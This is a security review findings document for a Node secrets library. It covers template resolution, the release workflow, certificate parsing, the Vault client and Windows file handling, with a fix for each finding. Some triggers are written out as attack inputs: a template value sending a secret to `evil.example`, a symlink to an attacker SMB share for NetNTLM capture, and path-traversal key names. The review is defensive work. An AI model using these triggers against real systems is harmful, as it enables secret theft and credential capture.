# Security review findings — 2026-12-22

Findings from a security review of the whole repository, written to be worked through on another
machine. Each item says where the problem is, what triggers it, how sure we are, and the suggested
fix. Tick an item off once it's fixed or a decision is recorded against it.

- **Reviewed at:** branch `feature/AddNativeEncryptDecrypt`, commit `9135227`. Line numbers refer to
  that commit; search by the quoted code if they have moved.
- **Scope:** every non-test source file in every package, the three N-API add-ons, the build and
  provisioning scripts, the GitHub workflows and the lockfile.
- **Overall:** no critical or high-severity vulnerability in the code. Two medium findings (one
  depends on GitHub settings that could not be inspected), two low-to-medium, and a set of lows and
  hardening notes.

**How sure we are.** *Reproduced* means a proof of concept ran against the built `dist` on Linux
under Node 22. *Code-traced* means the path was confirmed by reading the code but not run.
*Unconfirmed* means it depends on platform behaviour or settings that could not be checked. Nothing
was run on Windows or macOS, and the C add-ons were not fuzzed.

## Contents

- [Medium](#medium): M1 template resolution, M2 release gate
- [Low to medium](#low-to-medium): LM1 certificate parser differential, LM2 Vault path parameters
- [Low](#low): L1–L14
- [Hardening](#hardening): H1–H14
- [Needs checking outside the repo](#needs-checking-outside-the-repo)
- [Found sound](#found-sound)

---

## Medium

### M1. Every value in a `ResolvingProtectedCacheCollection` is treated as a template

- [x] Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`): `add` is plain, `addTemplateSource` resolves, as in .NET.

**Where:** `packages/integration-configurationresolver/src/resolvingcollection.ts`, `#locate`
(lines 194–221) and `#resolve` (236–273).

```ts
const length = await source.decrypt(name, value, signal);
const template = value.subarray(0, length);
const reader = new ConfigurationItemReader(this.token);
if (reader.readKeys(template).length === 0 && !this.#hasEscapedItem(template)) { ...plain... }
let bound = length;
for (const key of reader.keys()) bound += (await findSource(sources, key, signal)).maxLength;
```

Every value fetched from every source is scanned for `${…}` items, and the keys the resolver is
allowed to resolve are the keys read from that same value. The allow-list therefore restricts
nothing.

**Status:** reproduced.

**(a) Cross-secret read.**
- **Who:** anyone who can write one value in any source — a tenant- or integration-supplied value
  stored with `ProtectedCache.add`, or a low-privilege secret in a shared vault.
- **Trigger:** set the value to `https://evil.example/?x=${db-password}`.
- **Impact:** whoever reads that name gets the other secret substituted in. The PoC printed
  `tenant-webhook-url => https://evil.example/?x=S3cr3t!`.
- **Documented?** Partly: "Templates are trusted" and the security note in
  `docs/how-to/resolve-configuration-templates.md`. But no source can opt out, so safety depends on
  every writer of every source being fully trusted.

**(b) Ordinary secrets that happen to contain `${…}`. Not documented.**
- **Trigger:** a secret such as `Xy${hunter2}Zq` — a generated password, or a stored script or
  `.env` snippet.
- **Leak:** the inner bytes become a JS string and are used as a lookup name against every source,
  twice. For a remote cache, a fragment that passes the store's name rule is sent as the secret ID,
  so part of a secret lands in the store's request and audit logs. It also appears in
  `ConfigurationKeyError.key`, and in telemetry `name` attributes when sensitive logging is on. This
  contradicts the package's "never becomes a string" claim.
- **Availability:** the lookup throws `ConfigurationKeyError (NotFound)`, so the secret can't be read
  through the collection.
- **Silent substitution:** if a secret by that name does exist, the value is rewritten with it.
- **Related, documented:** `$${` in a stored value is silently rewritten to `${`.

**Fix:**
1. Make template resolution opt-in per source, e.g. `add(source, { templates: true })` or a separate
   `addTemplateSource(...)`. Values from other sources are returned verbatim.
2. Optionally let the caller restrict which names or sources an item may resolve from.
3. At minimum, document (b) and tell operators to escape `${` in stored secrets.

**Test to add:** a plain source holding `Xy${other}Zq` is returned byte-for-byte, and no lookup of
`other` reaches any source.

### M2. The release "tag must be on main" check runs from the tagged commit

- [ ] GitHub settings checked
- [x] Fixed or accepted (2026-12-22, phase 1 of the remediation plan, `42186ba`): releases run from `main` by `workflow_dispatch`, and the workflow creates the tag. Still depends on the settings above.

**Where:** `.github/workflows/release.yml`: trigger `push: tags: "v*.*.*"` (lines 75–78), the check
(119–135), `environment: release` (164, 241, 291), header note (69–70).

```yaml
if ! git merge-base --is-ancestor "$commit" refs/remotes/origin/main; then
```

**Status:** unconfirmed; it depends on settings that could not be read.

**Mechanism.** A tag push runs the `release.yml` of the tagged commit. The check therefore lives in
a file the person pushing the tag controls.
- npm trusted publishing matches only the repository, workflow file name and environment
  (`scripts/configure-trusted-publishing.sh:76`), not the ref.
- An environment rule of "tags matching v*" is satisfied by any such tag.
- `vars.HKDFGUARD_PUBLISH_NPM` (line 237) is read by that same file, so it gates nothing.

**Who:** anyone who can push a tag — a write collaborator, a leaked token or deploy key, a
compromised maintainer machine. No merge rights to main are needed.

**Trigger:** push an unmerged commit whose `release.yml` drops the checks but keeps the file name and
`environment: release`, then tag it `v9.9.9`.

**Impact:** arbitrary code published as all 22 `@runsecure/hkdfguard-*` packages, with valid
provenance.

**Severity depends on settings:**

| Settings | Severity |
|---|---|
| No required reviewers on `release`, and no tag ruleset on `v*` | High |
| Both in place, self-approval blocked, no admin bypass | Informational |

**Fix:**
1. Add a tag ruleset on `v*` restricting create, update and delete to release managers.
2. Require reviewers on the `release` environment, block self-approval and disable admin bypass.
3. Stronger: bind the environment to `main` and release via `workflow_dispatch` or a push to main,
   so the OIDC `environment` claim can only come from the branch-protected workflow. The workflow
   can then create the tag itself.

**Related (part of M2):**

The stale `NPM_TOKEN` comment in `configure-trusted-publishing.sh` is corrected, `latest` can no
longer move to a lower version, and H9's job split is in (2026-12-22, phase 1 of the remediation plan, `42186ba`). The two boxes below still need
the settings checked.
- [ ] **Leftover npm token.** `scripts/configure-trusted-publishing.sh:9-11` still says "the first
  release publishes with the release environment's NPM_TOKEN secret; delete the secret and its token
  once this script has run". `release.yml` up to `5d4e4fe` (2026-12-09) used
  `secrets.NPM_TOKEN`. If that secret or the npm token still exists, an M2-style run could
  exfiltrate a long-lived publish token. Confirm the secret is deleted and the token revoked, set
  each package to disallow token publishing, and correct the stale comment (it contradicts
  `release.yml:63-68`).
- [x] **Old commits can be re-tagged.** **Closed (2026-12-22): the `v*` tag ruleset is set.** Commits `f878df0` through `e25f5e0` (versions 0.1.0, 0.9.0,
  0.9.1) carry a `release.yml` with no ancestor check, `environment: release` only on the publish
  job, and `NPM_TOKEN`. Tagging one of them, e.g. `v0.9.1`, runs that older workflow and could move
  `latest` backwards. The tag ruleset fixes this too. Also consider refusing in the publish step to
  move `latest` to a lower version than the registry's.

---

## Low to medium

### LM1. One certificate's bytes parse as two different certificates

- [x] Fixed in options-certificate (2026-12-22, phase 1 of the remediation plan, `42186ba`). Not refused: wrapped as PEM, the outer certificate parses the same in both readers.
- [x] Fixed in integration-hashicorpvault (2026-12-22, phase 1 of the remediation plan, `42186ba`). Tested end to end: the hidden CA is no longer trusted.

**Where:** `packages/options-certificate/src/x509.ts:24-32`.

```ts
const copy = Buffer.from(data);
x509 = new X509Certificate(copy);                                    // tries PEM first, then DER
const [tbs] = der.sequence(der.read(copy), 'A certificate', 3, 3);   // the package's own DER reader
```

**Mechanism.** `new X509Certificate(buffer)` tries a PEM read before DER. If the DER bytes contain
`\n-----BEGIN CERTIFICATE-----…-----END CERTIFICATE-----` anywhere (an extension's OCTET STRING, for
example), Node returns that embedded certificate B. The package's own reader takes subject,
`notBefore` and `notAfter` from the outer certificate A. Every path into `parseCertificate` passes
decoded DER: PEM files, DER files, PKCS#12 certificate bags, and Windows and macOS store
certificates.

**Status:** reproduced. Outer `CN=outer-A`, valid to 2027; inner `CN=inner-B`, expired 2020:

```
der.ts subject        : CN=outer-A | notAfter 2027-12-22T20:21:10.000Z
node X509 subject     : CN=inner-B | validTo Feb  1 00:00:00 2020 GMT
x509.raw equals input : false
```

**Which certificate each decision uses:**

| Decision | Uses |
|---|---|
| Validity-now check (`loader.ts:142`, `:177`) | A |
| Store subject match (`loader.ts:175`) | A |
| `LoadedCertificate.subject` / `notBefore` / `notAfter` | A |
| Certificate handed to TLS (`loaded.ts:390`, `cert` and `ca`) | A |
| Key-to-certificate match (`x509.ts:91-96` `leafFirst`, `loader.ts:313`) | B |
| `LoadedCertificate.certificate` / `publicKey` / `chain` (`loaded.ts:251-278`) | B |
| Signature scheme selection (`resolveSignature(…, this.publicKey)`) | B |

**Who:** whoever influences the bytes of a certificate the operator installs — a pinned partner
certificate, a trust-store entry, a private-CA certificate with requester-controlled extensions. The
operator inspects it with `openssl x509 -text` or a fingerprint and sees A; the application gets B.

**Impact:**
- With `requirePrivateKey: false`, an application that verifies signatures or pins with
  `loaded.publicKey` or `loaded.certificate` uses a key nobody reviewed, and B's expiry is never
  checked.
- With a key file, a key belonging to the expired B loads and passes the validity check under A's
  dates. `sign()` works; `createSecureContext` then fails closed on the key mismatch.

**Severity:** low where certificate files come only from the administrator; medium where any
certificate content originates from a third party.

**Same pattern in the Vault client (code-traced only):**
`packages/integration-hashicorpvault/src/tls.ts:416-418` (`toCertificate` does
`new X509Certificate(der)`), used at line 269 as `toCertificate(certificate.der).toString()` for
trust-store CAs. The CA Node trusts for the Vault connection would be B, not the certificate in the
bag.

**Fix (both places):** never hand raw DER to `X509Certificate`. Wrap it first, e.g.
`new X509Certificate(encodePem('CERTIFICATE', copy))`, then require `x509.raw.equals(copy)` and fail
closed otherwise.

**Test to add:** build a certificate with a PEM block in an extension's value and assert it is
refused. The test CA under `packages/options-certificate/testdata` or a throwaway `openssl` CA will
do.

### LM2. A `/` in a generated Vault method's path parameter reaches a sibling endpoint

- [x] Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`): `escapeSingleSegment` for every parameter but `path` and the mount path.

**Where:** `packages/integration-hashicorpvault/src/sender.ts:53-63` (`escapePathSegment`), used by
every generated method, e.g. `generated/secrets-api.ts` `'/v1/transit/keys/' + escapePathSegment(name)`.

```ts
// Escaped, a '/' is %2F - which Vault decodes back, so "../sys" would still climb out of the mount.
if (hasDotSegment(String(value))) throw ...
```

Only dot segments are refused. A `/` is encoded as `%2F`, which Vault decodes before routing.

**Status:** reproduced against a loopback server.

**Who:** whoever controls a value the application passes as a single-name parameter: transit key
name, role name, accessor.

**Trigger:** `client.secrets.transitCreateKey('victim/rotate', {})` sends
`POST /v1/transit/keys/victim%2Frotate`, which Vault routes as `transit/keys/victim/rotate`. A
tenant-supplied "new key name" rotates someone else's key. `victim/config` reaches the key-config
endpoint, where `exportable` and `allow_plaintext_backup` are valid fields.

**Limits:** stays inside the mount; the token's policy still applies; the application must pass
untrusted names. vault-client-go's `url.PathEscape` behaves the same.

**Fix:** have `scripts/generate-vault-client.mjs` tell multi-segment parameters (KV and cubbyhole
`path`) from single-segment ones, and refuse `/` and `%2F` in the single-segment ones. The same
applies to `mountPath` unless nested mounts are meant to be supported. Document that names passed to
the client must be validated.

---

## Low

### L1. The Vault client's default retry policy replays non-idempotent writes

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): a write is retried only if the connection was never made or on 412, 429 or 503; unwrap never. `RetryPolicy` gets the attempt's method, path and `mayHaveReachedVault`.

**Where:** `packages/integration-hashicorpvault/src/retry.ts:27-30`, `src/client.ts:707-733`.

```ts
if (failure !== undefined) return !isCertificateFailure(failure);
return statusCode === 0 || statusCode === 412 || statusCode === 429 || (statusCode >= 500 && statusCode !== 501);
```

No method check.

**Status:** reproduced. `auth.tokenCreate({})` reached the server three times when the connection
dropped after the request arrived.

**Impact:**
- Duplicate live tokens or secret IDs that nobody tracks or revokes.
- Duplicate KV v2 versions (without `cas`), and double transit rotation.
- `sys/wrapping/unwrap` is single-use, so a replay after a lost answer fails with "wrapping token is
  not valid" — which reads like an interception alarm.

This matches go-retryablehttp, and the how-to says requests are "retried as vault-client-go retries
them".

**Fix:** by default retry POST, PUT and DELETE only when the request provably never reached Vault:
connect-phase errors, 412, 429, and 503 sealed or standby. Never retry `sys/wrapping/unwrap`. If
parity is kept, document the replay explicitly.

### L2. `VaultResponseError.rawResponseBytes` is an enumerable, unzeroed copy of the response body

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): not enumerable, at most 64 KiB, and `toJSON()` leaves it out and quotes the errors as the message does.

**Where:** `packages/integration-hashicorpvault/src/response.ts:228-229`, `src/client-errors.ts:15,28`.

```ts
const raw = body.length > 0 ? Uint8Array.from(body) : undefined;
```

**Status:** reproduced. `JSON.stringify(error)` produced
`{"code":...,"errors":[],"rawResponseBytes":{"0":123,"1":34,...`.

**Impact:** the code deliberately keeps the body out of the message because it "may hold a secret",
but any logger that serialises an error's own properties writes it out anyway. A KV v2
deleted-version 404 carries custom metadata, and a proxy's page can carry anything. The copy is also
never wiped. `errors` is likewise enumerable, unsanitised and untruncated, unlike the message.

**Fix:** make `rawResponseBytes` non-enumerable or move it behind a method, add a `toJSON()` that
omits it, and consider capping its size.

### L3. Security-relevant Vault options are read live from the caller's mutable object

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): the options (and `retry`) are copied once and frozen; `options` returns the copy.

**Where:** `packages/integration-hashicorpvault/src/client.ts`. The options object is stored by
reference (line 273) and exposed by `get options()` (288–290). Three settings are read per request:
`rateLimiter` (634), `followRedirects` (687), `allowUnencryptedHttp` (695).

**Status:** reproduced. With redirects off, the client refused a 307. After
`options.followRedirects = true` was set on the object passed to the constructor, the next request
followed the redirect and sent `X-Vault-Token`, `X-Vault-Namespace` and the body to another port.

**Who:** in-process code that can reach `client.options` or the original object, such as a plugin or
a shared configuration object that is reused and mutated. The address and TLS settings are already
snapshotted; these three are not.

**Fix:** copy and freeze the validated values in the constructor, and return a frozen copy from
`options`.

### L4. `X-Vault-Index` from any response is stored and echoed back unvalidated

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): recorded only from a 2xx of the configured address, only if it parses; a request still answered 412 after its retries drops the states.

**Where:** `packages/integration-hashicorpvault/src/replication.ts:150-154` (`record`) and 100–118;
recorded at `src/client.ts:648`, sent at 813. Only with `enforceReadYourWritesConsistency`.

**Status:** reproduced. A response header `X-Vault-Index: bogus-state-from-server` appeared on every
later request.

**Who:** whoever answers as Vault — a compromised standby, a reverse proxy, or the redirect target
when `followRedirects` is on (its headers are recorded too).

**Impact:** a well-formed state for the right cluster with a far-future index is kept as "newer" for
the client's lifetime, and by copies of it. Every later request is answered 412 and retried until it
times out: a lasting denial of service from one response. The client cannot verify the state's HMAC.

**Fix:** record only syntactically valid states (`VaultReplicationState.parse`), only from 2xx
responses of the configured origin, and drop cached states after repeated 412s.

### L5. A superseded ephemeral key can stay decryptable for about twice the retention

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): the rotation records when it supersedes a key, and an unref'd timer retires it when its retention runs out (also with rotation disabled). The README sizing rule is now `ceil(retention / interval) + 2`.

**Where:** `packages/dek/src/keyring.ts`: `Rotation.retire` (372–389), called from `#rotateOnce`
(352), driven by `setInterval` (246).

```ts
if (version !== current && !this.supersededAt.has(version)) this.supersededAt.set(version, now);
...
if (version === current || now - since < this.retentionMs) continue;
```

**Status:** code-traced.

**Mechanism:**
- Retirement only runs inside a rotation.
- `since` is taken after `await this.createKey(...)` in the rotation that superseded the key.
- With interval equal to retention (the default, 24 h and 24 h), the next rotation sees
  `interval + jitter + (d₂ − d₁)`, where `d` is each rotation's key-creation time.
- When `d₂ < d₁` the comparison misses by milliseconds and the key survives one more rotation. For
  native ephemeral keys `d` is a TPM operation of tens to hundreds of milliseconds, so this happens
  about half the time.

**Impact:**
- The key stays registered, and its native session open, for about 48 h instead of 24 h, against
  the README's "then the next rotation retires it".
- The README's sizing rule for `max_wrapped_sessions` ("about retention / interval + 1") can be one
  short. A rotation would then fail with `sessionLimitReached`, which fails closed.

**Related, by design:** retention is only enforced at rotations. With
`disableEphemeralKeyRotation`, or a long interval and a short retention, a superseded key lives until
the next rotation, up to 596 h.

**Fix:** take `now` when the timer fires, before key creation; or compare with a tolerance; or
schedule a one-shot, unref'd retirement timer at `supersededAt + retentionMs`, clamped to 2³¹−1 ms.
Also correct the doc comment at lines 368–370.

### L6. `invalidate` on a resolving collection misses other spellings of the name

- [x] Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`): every spelling is forgotten, and at most eight are kept.

**Where:** `packages/integration-configurationresolver/src/resolvingcollection.ts`: `storeKey`
(line 299), `#plain` (80), `invalidate` (136–141).

```ts
return /[!A-Z]/.test(name) ? name.replace(/[!A-Z]/g, ...) : name;   // each spelling is its own entry
...
const resolved = this.#resolved.remove(key);
return this.#plain.delete(name) || resolved;
```

The collection matches names exactly, but its usual sources (`ProtectedCache`, the Azure cache,
`ReadOnlyProtectedCache`) ignore ASCII case. So `conn`, `Conn` and `CONN` each resolve and are cached
separately.

**Status:** reproduced. After the referenced secret changed and `invalidate("conn")` was called,
`conn` returned the new value and `CONN` still returned the old password.

**Also:** whoever influences lookup names gets up to 2ⁿ cached copies of one template (n letters in
the name), each up to `maxResolvedLength` (1 MiB). `FilePerSecretCache` already guards against this
with `MAX_CACHED_SPELLINGS = 8`.

**Fix:** have `invalidate` drop every spelling that folds to the same match key, and cap cached
spellings per folded name as `FilePerSecretCache` does.

### L7. A decrypted PKCS#12 private key is left unwiped when the bag's attributes are malformed

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): a bag's attributes are read before its key is copied or decrypted.

**Where:** `packages/abstractions/src/internal/pkcs12.ts:493` (shrouded key bag) and 488–490 (plain
key bag).

```ts
contents.keys.push({ der: decryptPrivateKeyInfo(value.encoding, password, budget, options.noun), ...attributesOf(items[2]) });
```

**Status:** code-traced.

**Mechanism:** `der` is evaluated first. `attributesOf` (509–523) can then throw `DerError`. The
plaintext PKCS#8 buffer is not yet in `contents.keys`, so the `contents.wipe()` in
`readAuthenticatedSafe`'s catch never reaches it.

**Impact:** contradicts `packages/options-certificate/README.md:163-165` ("every … decrypted buffer is
a `Buffer` zeroed once used"). Not exploitable without access to process memory.

**Fix:** compute `attributesOf(items[2])` before decrypting, or wrap it in try/catch and wipe the key.

### L8. One error message echoes a value that may be a secret

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): a refused path, or a refused secret name, is described by its type and length.

**Where:** `packages/native/src/secretsource.ts:121`.

```ts
throw new InvalidArgumentError(`The protected-secret file for '${name}' must be a fully qualified path, not '${String(path)}'.`);
```

**Status:** code-traced.

**Impact:** a caller who passes a name→secret map instead of name→path gets the secret in the
exception and in any log. Every other message in scope avoids echoing values.

**Fix:** describe the value without quoting it (its type and length, for example).

### L9. Windows: any account that can read a trusted file can stall the event loop

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`; not yet run on Windows): the async API opens on a worker thread (`openFileAsync`, `napi_async_work`); a path whose open timed out is refused at once with `EBUSY` for 30 seconds, in securefile itself, so both caches and every other caller get it. The README says to limit who may read the folder. The wiring is tested with a fake add-on on every platform; the C compiles with mingw-w64 (`-Wall -Wextra -Werror`).

**Where:** `packages/securefile/native/hkdfguard_securefile.c:346-400` (`OPEN_TIMEOUT_MS 5000`,
`open_for_reading`, run synchronously on the JS thread); `packages/securefile/src/trustedfile.ts:315-323`;
`packages/cache-jsonsecretsfile/src/cache.ts:210`.

**Status:** code-traced. The source comment at `.c:346-349` already acknowledges the oplock case.

**Who:** a local unprivileged user with read access to the file. That is common: secrets files hold
ciphertext and certificates are public.

**Trigger → impact:**
- Holding an opportunistic lock and not acknowledging the break blocks each open for 5 s on the
  main thread, so the whole process stalls.
- Opening the file with share mode 0 makes every read fail `EBUSY` while the handle is held.
- `JsonSecretsFileReadOnlyCache` deliberately doesn't memoise `EBUSY`, so each lookup on a
  not-yet-loaded file pays the 5 s again. `FilePerSecretCache` pays it per uncached name.

**Fix:** run the open on a worker thread or `napi_async_work` for the async API. Memoise the
oplock-timeout `EBUSY` for a short back-off in the caches. Document that the file's read ACL should
be limited to the service and deployers.

### L10. Windows: the trusted file is opened, following reparse points, before any trust check

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`; not yet run on Windows): every folder is checked from the drive root down (attributes before permissions) before the open; the open uses `FILE_FLAG_OPEN_REPARSE_POINT` and `SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION`, and a handle that is a reparse point or not a disk file is refused. The post-open checks stay. `windows.ts`'s claim is corrected. Any reparse point on the file is refused, including deduplicated and cloud-placeholder files, as folders already were.

**Where:** `packages/securefile/src/trustedfile.ts:228-248`. `open(addon, full)` at line 234 runs
before `verifyFinalPath` (243), `verifyTrustedOnly` (247) and `verifyFolders` (248). The open itself
is `hkdfguard_securefile.c:389-390`, with no `FILE_FLAG_OPEN_REPARSE_POINT` and no
`SECURITY_SQOS_PRESENT`.

**Status:** unconfirmed. The ordering is certain; whether an unprivileged user can build the redirect
on current Windows builds was not tested.

**Claim it contradicts:** `packages/securefile/src/windows.ts:11-12` says paths are "refused before
anything is opened, so no server named in a path is ever contacted". That holds only for the literal
path string.

**Who:** a local user who can create an entry in some folder on the configured path, i.e. the path
is already in an untrusted place — the case the library exists to refuse safely.

**Trigger → impact:** plant a symlink to `\\attacker\share\x` (needs SeCreateSymbolicLinkPrivilege or
Developer Mode), or a junction plus object-manager symlink, or a link to a named pipe or device.
- The service account makes an outbound SMB authentication, enabling NetNTLM capture or relay.
- Or it opens a pipe at the default impersonation level, or blocks in a device open until the 5 s
  cancel.
- The read is still refused; no untrusted content is returned.

**Fix:** verify the folders top-down (owner, DACL, not a reparse point) before opening. Open with
`FILE_FLAG_OPEN_REPARSE_POINT` and refuse a handle that is a reparse point. Pass
`SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION`. Keep the post-open final-path check.

### L11. Linux: a bare-name `LD_AUDIT` entry is never verified

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): a bare-name `LD_AUDIT` entry is refused; a full path is checked as before.

**Where:** `packages/native-interop/src/linuxpolicy.ts:363-371` (`linuxVerifyEnvironment`) and
459–476 (`linuxVerifyPreloaded`).

```ts
if (entry !== '' && (entry.includes('/') || entry.includes('$'))) verifyVariableLocation(...)
```

Bare names are skipped before loading for both `LD_PRELOAD` and `LD_AUDIT`, but the post-load check
walks only `LD_PRELOAD`. `linuxpolicy.test.ts:183` accepts `LD_AUDIT=...:libaudit.so`.

**Status:** code-traced.

**Gap:** the header comment (lines 16–21) says every location `LD_AUDIT` names must pass the path
checks. An audit module sees, and can redirect, every symbol binding of `libhkdfguard`.

**Why only low:** setting it needs control of the startup environment, which already gives
`NODE_OPTIONS`. A bare name is found only via the checked `LD_LIBRARY_PATH`, the executable's
RUNPATH, or system directories.

**Fix:** refuse any bare-name `LD_AUDIT` entry, or refuse `LD_AUDIT` entirely. `RTLD_NOLOAD` can't
see audit modules, which live in their own namespace.

### L12. Windows test provisioning: the elevated recursive delete can be raced through a junction

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`; not yet run on Windows): the delete is by handle (C# through `Add-Type`): each folder opened as itself, checked and listed through its handle, each entry opened relative to it with `FILE_OPEN_REPARSE_POINT` and deleted through its own handle. The script parses in PowerShell, and the C# compiles as C# 5; neither has run on Windows.

**Where:** `packages/native-interop/scripts/provision-windows-test-key.ps1:320-338`
(`Remove-TreeWithoutFollowingLinks`), called at 380–388 under `-Remove`.

```powershell
$attributes = [IO.File]::GetAttributes($Path)
if ($attributes -band [IO.FileAttributes]::ReparsePoint) { ...delete the link; return }
[IO.File]::SetAttributes($Path, [IO.FileAttributes]::Normal)
foreach ($entry in @([IO.Directory]::EnumerateFileSystemEntries($Path))) { Remove-TreeWithoutFollowingLinks $entry }
```

**Status:** unconfirmed (no Windows host to race it on).

**Who:** a process running as the test account, when that account is a separate non-admin user
(`-TestAccount`). The test account has FullControl of everything in `<root>\<user>-tests`. With the
default (the admin's own account) this only crosses UAC, which is not a security boundary.

**Trigger → impact:** flip a subdirectory between a real directory and a junction to, say,
`C:\ProgramData\<service>` while an administrator runs `-Remove`. If the swap lands between
`GetAttributes` and `EnumerateFileSystemEntries`, the elevated script deletes the junction target's
contents. Arbitrary delete as administrator is a known escalation primitive. The script header
(lines 23–26) claims it "never follows a link there", which holds only without a race.

**Note:** the script ships in the npm package (see H11).

**Fix:** delete by handle — open each directory with `FILE_FLAG_OPEN_REPARSE_POINT`, check the
reparse attribute on the handle, then enumerate and delete relative to it. Alternatively, take
ownership and reset ACLs recursively without following links (`icacls /L`) and delete only once the
test account's access is gone.

### L13. Latent heap over-read in `posix_acl`

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): a zero-size attribute returns an empty buffer (which the decoder refuses) without a second read, and `got > size` is asked again. Compiled for Linux (gcc 14, `-Wall -Wextra`, no warnings); not run on a Linux host.

**Where:** `packages/securefile/native/hkdfguard_securefile.c:623-645`.

**Status:** code-traced; probably unreachable on mainline filesystems.

**Mechanism:** if the first `lgetxattr(..., NULL, 0)` returns 0, the code allocates 1 byte and calls
`lgetxattr(path, ..., data, 0)`. A size of 0 is the size-query form, so it can return N > 0 without
writing anything. `napi_create_buffer_copy(env, (size_t)got, data, ...)` then copies N bytes from the
1-byte allocation. The bytes reach only the ACL parser, which would refuse the file.

**Fix:** treat `size == 0` as malformed, and reject `got > size`.

### L14. Network-filesystem deny-list is incomplete

- [x] Fixed (2026-12-22, phase 2 of the remediation plan, `d0aba79`): 9P, vboxsf and kAFS added. FUSE is still allowed.

**Where:** `packages/securefile/src/unix.ts:278-280` (`NETWORK_FILESYSTEMS`).

**Missing:**
- 9p (`0x01021997`), used by WSL2 `/mnt/*` and VM shares
- vboxsf
- in-kernel kAFS (`0x6B414653`); only OpenAFS's magic is listed

FUSE is intentionally allowed, per the comment.

**Impact:** on these filesystems, write authority is decided by a server or host that `lstat` and the
POSIX ACL don't describe. It matters only if an administrator places a trusted file there.

**Fix:** add 9p, vboxsf and kAFS. Consider an allow-list of local filesystem types, or an opt-in for
FUSE.

---

## Hardening

Not vulnerabilities on their own. Listed roughly by value.

- [x] **H1. PKCS#12 key derivation blocks the event loop.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): the budget charges hash blocks (`ceil(keyLength / hashLength) × iterations`), at most 600,000 iterations per derivation and 2,400,000 blocks per file, checked before any hashing; the comment no longer claims reading can't take long. `pkcs12Kdf`
  (`packages/abstractions/src/internal/pkcs12.ts:291-341`) is a synchronous JS loop of `createHash`
  calls.
  - Measured: 1,000,000 SHA-1 iterations for a 24-byte 3DES key took about 10 s; 1,000,000 SHA-512
    iterations for a MAC key took about 5.7 s.
  - The budget (line 151, caps at 36–37) counts iterations, not hash calls. A 24-byte key with SHA-1
    needs two rounds, so 3DES PBE (553–554) is charged 2× but costs 3×. Worst case under the
    4,000,000 cap is about 30 s (extrapolated). The source comment says reading "can't … take
    minutes".
  - Fix: charge `ceil(length / u) × iterations`, lower the caps (600k per derivation is plenty), or
    derive off-thread.
- [x] **H2. DER memory amplification before any MAC check.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): `children` stops at 4,096 elements per container (`MAX_CHILDREN`), and `sequence()` and `only()` at their maximum; 1 MiB of NULs is refused in well under a second. `der.children`
  (`packages/abstractions/src/internal/der.ts:80-89`). A 4 MiB file of two-byte elements built about
  2.1 million elements: 2.2 s, 564 MiB heap. A 1 MiB file (the Vault limit): 630 ms, 139 MiB. Fix:
  cap the element count per container, or have `sequence()` stop at `maximum + 1`.
- [x] **H3. Trust-only PKCS#12 with no password is read with no MAC.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): decision D5: the README now says a file given without a password is read without an integrity check, and that a password makes the MAC required. `validator.ts:111` requires a
  password only when `requirePrivateKey`; `pkcs12.ts:55-58` derives `requireIntegrity` from the
  password. `packages/options-certificate/README.md:105-106` says the password "is still needed, for
  its integrity check". Either require it or correct the README.
- [x] **H4. A wrong `kvVersion` or a JSON-speaking proxy can look like "secret missing".** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): checked against Vault 1.19 in a dev container: a KV v2 mount read at a v1 path answers 404 with only a warning and no `errors` member. `readKvRefusal` takes "missing" only from Vault's two answers for it - `{"errors":[]}`, or a deleted KV v2 version's `data` with `metadata` and null `data` (which has no `errors` member, so "require `errors`" alone would have broken it) - with no warning; the warnings are quoted otherwise.
  `packages/cache-hashicorpvault/src/cache.ts:209` and `packages/pipeline-hashicorpvault/src/writer.ts:190`:
  `if (status === 404 && errors !== undefined && errors.length === 0) return;`. Any 404 whose JSON
  body has no `errors` member counts as missing, including a gateway's `{"message":"no route"}`.
  Recalled from Vault's behaviour, not tested: a KV v2 mount read at a v1 path answers 404 with
  `errors: []` and a warning. The pipeline fails closed; the cache depends on what the application
  does with a missing secret. Fix: treat a 404 carrying `warnings` as a failure, and require
  `errors` to be present before calling it missing.
- [x] **H5. `VAULT_SKIP_VERIFY` and `VAULT_CACERT_BYTES` work from the environment alone.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): decision D4: `VAULT_SKIP_VERIFY=true` is refused unless `fromEnvironment`'s third argument has `allowInsecureFromEnvironment: true`; `VAULT_CACERT_BYTES` is left as it is.
  `packages/integration-hashicorpvault/src/client-options.ts:186-187, 194-195`, through
  `fromEnvironment()`. This matches vault-client-go and emits `HKDFGUARD_VAULT_TLS_UNVERIFIED`
  (`tls.ts:167-172`). Consider requiring an explicit `allowInsecureFromEnvironment` opt-in. Redirects
  and unencrypted http can't be enabled from the environment.
- [x] **H6. Unbounded Vault retry settings.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): `retryMax` must be a whole number up to `VaultRetryOptions.MAX_RETRY_MAX` (100), from options and `VAULT_MAX_RETRIES` alike; with retries bounded, a zero timeout is no longer an endless loop. `client.ts:251, 274`: `retryMax` isn't validated (a
  `NaN` or huge `VAULT_MAX_RETRIES` retries without limit), and `requestTimeoutMs: 0` or
  `VAULT_CLIENT_TIMEOUT=0` removes the deadline. Together that is an endless loop. Clamp `retryMax`.
